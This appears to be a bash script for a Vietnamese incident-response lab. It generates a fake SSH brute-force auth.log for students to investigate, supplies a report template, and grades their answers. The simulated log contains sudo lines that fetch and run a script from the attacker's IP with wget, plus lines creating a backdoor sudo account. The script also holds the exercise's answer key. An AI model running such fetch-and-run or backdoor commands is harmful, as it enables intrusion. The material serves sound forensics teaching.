#!/usr/bin/env bash
# Lab c3-b5 — Dự án: điều tra auth.log bị brute-force
# Cách dùng: bash lab.sh setup | check | reset

LAB_ID="c3-b5"
LAB_TITLE="Dự án: điều tra auth.log bị brute-force"
source "$(dirname "${BASH_SOURCE[0]}")/../lib/lab-common.sh"

HOST="web01"
ATTACKER="185.220.101.47"
EXP_USERS="root
admin
oracle
test
ubuntu
deploy"

# _ts GIÂY_TỪ_NỬA_ĐÊM → "Dec 10 HH:MM:SS"
_ts() { printf 'Dec 10 %02d:%02d:%02d' $(($1 / 3600)) $(($1 % 3600 / 60)) $(($1 % 60)); }

# _log GIÂY TIẾN_TRÌNH THÔNG_ĐIỆP → một dòng kiểu syslog
_log() { printf '%s %s %s: %s\n' "$(_ts "$1")" "$HOST" "$2" "$3"; }

_gen_auth_log() {
  local t i u p
  local -a u2=(admin test)
  local -a users=(root admin oracle test ubuntu deploy)
  {
    # Hoạt động bình thường đầu đêm
    _log 301  "CRON[1001]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"
    _log 302  "CRON[1001]" "pam_unix(cron:session): session closed for user root"
    _log 1211 "sshd[1010]" "Accepted publickey for lan from 10.0.0.15 port 50122 ssh2: ED25519 SHA256:q2Wv0mockKeyLan"
    _log 1211 "sshd[1010]" "pam_unix(sshd:session): session opened for user lan(uid=1000) by (uid=0)"
    _log 1500 "sshd[1010]" "pam_unix(sshd:session): session closed for user lan"

    # Bot 1: dò mật khẩu root
    t=3720
    for ((i = 0; i < 12; i++)); do
      _log "$t" "sshd[$((1100 + i))]" "Failed password for root from 61.177.172.13 port $((40100 + i * 3)) ssh2"
      t=$((t + 9))
    done
    _log "$t" "sshd[1112]" "Connection closed by authenticating user root 61.177.172.13 port 40136 [preauth]"

    # Bot 2: thử vài user không tồn tại
    t=6000
    for ((i = 0; i < 6; i++)); do
      u="${u2[i % 2]}"
      p=$((33000 + i * 7))
      _log "$t"       "sshd[$((1200 + i))]" "Invalid user $u from 103.145.13.9 port $p"
      _log $((t + 2)) "sshd[$((1200 + i))]" "Failed password for invalid user $u from 103.145.13.9 port $p ssh2"
      t=$((t + 15))
    done

    # Kẻ tấn công chính: brute-force nhiều user
    t=7980
    for ((i = 0; i < 48; i++)); do
      u="${users[i % 6]}"
      p=$((51000 + i * 13))
      if [[ "$u" == root || "$u" == deploy ]]; then
        _log "$t" "sshd[$((1300 + i))]" "Failed password for $u from $ATTACKER port $p ssh2"
      else
        _log "$t"       "sshd[$((1300 + i))]" "Invalid user $u from $ATTACKER port $p"
        _log $((t + 1)) "sshd[$((1300 + i))]" "Failed password for invalid user $u from $ATTACKER port $p ssh2"
      fi
      t=$((t + 7))
    done
    t=$((t + 26))
    _log "$t" "sshd[1390]" "Accepted password for deploy from $ATTACKER port 51877 ssh2"
    _log "$t" "sshd[1390]" "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)"

    # Sau khi vào được
    _log 8475 "sudo[1480]" "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/wget http://$ATTACKER/x.sh -O /tmp/x.sh"
    _log 8475 "sudo[1480]" "pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)"
    _log 8500 "sudo[1495]" "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash /tmp/x.sh"
    _log 8501 "useradd[1502]" "new group: name=sysupdate, GID=1002"
    _log 8501 "useradd[1502]" "new user: name=sysupdate, UID=1002, GID=1002, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1"
    _log 8525 "usermod[1510]" "add 'sysupdate' to group 'sudo'"
    _log 8730 "sshd[1390]" "Received disconnect from $ATTACKER port 51877:11: disconnected by user"
    _log 8730 "sshd[1390]" "pam_unix(sshd:session): session closed for user deploy"

    # Sáng hôm sau: user nội bộ gõ nhầm mật khẩu một lần
    _log 10801 "CRON[1601]" "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"
    _log 28855 "sshd[2001]" "Failed password for lan from 10.0.0.15 port 50980 ssh2"
    _log 28870 "sshd[2003]" "Accepted publickey for lan from 10.0.0.15 port 50984 ssh2: ED25519 SHA256:q2Wv0mockKeyLan"
    _log 28870 "sshd[2003]" "pam_unix(sshd:session): session opened for user lan(uid=1000) by (uid=0)"
  } > "$LAB_DIR/auth.log"
}

do_setup() {
  _gen_auth_log
  cat > "$LAB_DIR/mau-bao-cao.md" <<'EOF'
# Báo cáo sự cố: <tiêu đề ngắn>

- Người điều tra: <tên bạn>
- Ngày lập: <ngày>
- Máy bị ảnh hưởng: web01

## Tóm tắt

<2-3 câu: chuyện gì đã xảy ra, nghiêm trọng tới mức nào>

## Dòng thời gian

| Thời điểm | Sự kiện |
|---|---|
| ... | ... |

## Chỉ dấu xâm nhập (IOC)

- IP tấn công: ...
- Tài khoản bị chiếm: ...
- Tài khoản lạ được tạo: ...
- File / URL độc hại: ...

## Khuyến nghị

1. ...
EOF
}

# --- Đáp án tính độc lập bằng awk -------------------------------------
_LOG() { printf '%s' "$LAB_DIR/auth.log"; }

# IP đứng sau chữ "from" trong các dòng Failed password
_failed_ips() {
  awk '/Failed password/ { for (i = 1; i < NF; i++) if ($i == "from") print $(i + 1) }' "$(_LOG)"
}

_top_failed_ip() {
  _failed_ips | sort | uniq -c | sort -k1,1nr | head -n 1 | awk '{ print $2 }'
}

_first_success_time() {
  awk -v ip="$(_top_failed_ip)" '/Accepted/ && index($0, ip) { print $3; exit }' "$(_LOG)"
}

_compromised_user() {
  awk -v ip="$(_top_failed_ip)" '/Accepted/ && index($0, ip) {
    for (i = 1; i < NF; i++) if ($i == "from") { print $(i - 1); exit } }' "$(_LOG)"
}

_new_account() {
  awk -F'name=' '/new user:/ { split($2, a, ","); print a[1]; exit }' "$(_LOG)"
}

_report_has_heading() {  # _report_has_heading "Tên mục"
  grep -qE "^#+[[:space:]]*$1" "$ANS_DIR/bao-cao.md" 2>/dev/null
}

_report_headings_ok() {
  _report_has_heading "Tóm tắt" &&
  _report_has_heading "Dòng thời gian" &&
  _report_has_heading "Chỉ dấu xâm nhập" &&
  _report_has_heading "Khuyến nghị"
}

_report_facts_ok() {
  local f="$ANS_DIR/bao-cao.md"
  [[ -f "$f" ]] || return 1
  grep -qF "$(_top_failed_ip)" "$f" &&
  grep -qF "$(_compromised_user)" "$f" &&
  grep -qF "$(_new_account)" "$f" &&
  grep -qF "x.sh" "$f"
}

do_check() {
  check "Câu 1: Tổng số lần đăng nhập thất bại" \
    "grep -c 'Failed password' auth.log" \
    ans_num q1.txt "$(awk '/Failed password/' "$(_LOG)" | awk 'END { print NR }')"

  check "Câu 2: IP có nhiều lần thất bại nhất" \
    "Lấy chữ đứng sau 'from' trên các dòng Failed password, rồi sort | uniq -c | sort -nr" \
    ans_eq q2.txt "$(_top_failed_ip)"

  check "Câu 3: Các username mà IP đó đã thử" \
    "Username là chữ đứng TRƯỚC 'from'. Nhớ cả dòng 'for invalid user X'. Ghi mỗi tên một dòng" \
    ans_set_eq users.txt "$EXP_USERS"

  check "Câu 4: Thời điểm IP đó đăng nhập thành công lần đầu" \
    "grep 'Accepted' auth.log | grep '<IP>' | head -1, ghi dạng: Dec 10 HH:MM:SS" \
    ans_has q4.txt "(^|[^0-9])$(_first_success_time)([^0-9]|$)"

  check "Câu 5: Tài khoản bị chiếm" \
    "Xem dòng Accepted của IP tấn công: 'Accepted password for <user> from ...'" \
    ans_eq q5.txt "$(_compromised_user)"

  check "Câu 6: Số IP khác nhau có ít nhất một lần thất bại" \
    "... | sort -u | wc -l. Có tính cả IP nội bộ gõ nhầm mật khẩu" \
    ans_num q6.txt "$(_failed_ips | sort -u | awk 'END { print NR }')"

  check "Câu 7: Tài khoản backdoor kẻ tấn công tạo ra" \
    "grep 'new user' auth.log" \
    ans_eq q7.txt "$(_new_account)"

  check "Báo cáo: bao-cao.md có đủ 4 mục (Tóm tắt, Dòng thời gian, IOC, Khuyến nghị)" \
    "cp mau-bao-cao.md answers/bao-cao.md rồi điền vào, giữ nguyên các tiêu đề ##" \
    _report_headings_ok

  check "Báo cáo: nêu rõ IP tấn công, tài khoản bị chiếm, tài khoản backdoor, file độc hại" \
    "Điền đầy đủ phần IOC: IP, user bị chiếm, user lạ mới tạo, tên file script tải về" \
    _report_facts_ok
}

lab_main "$@"
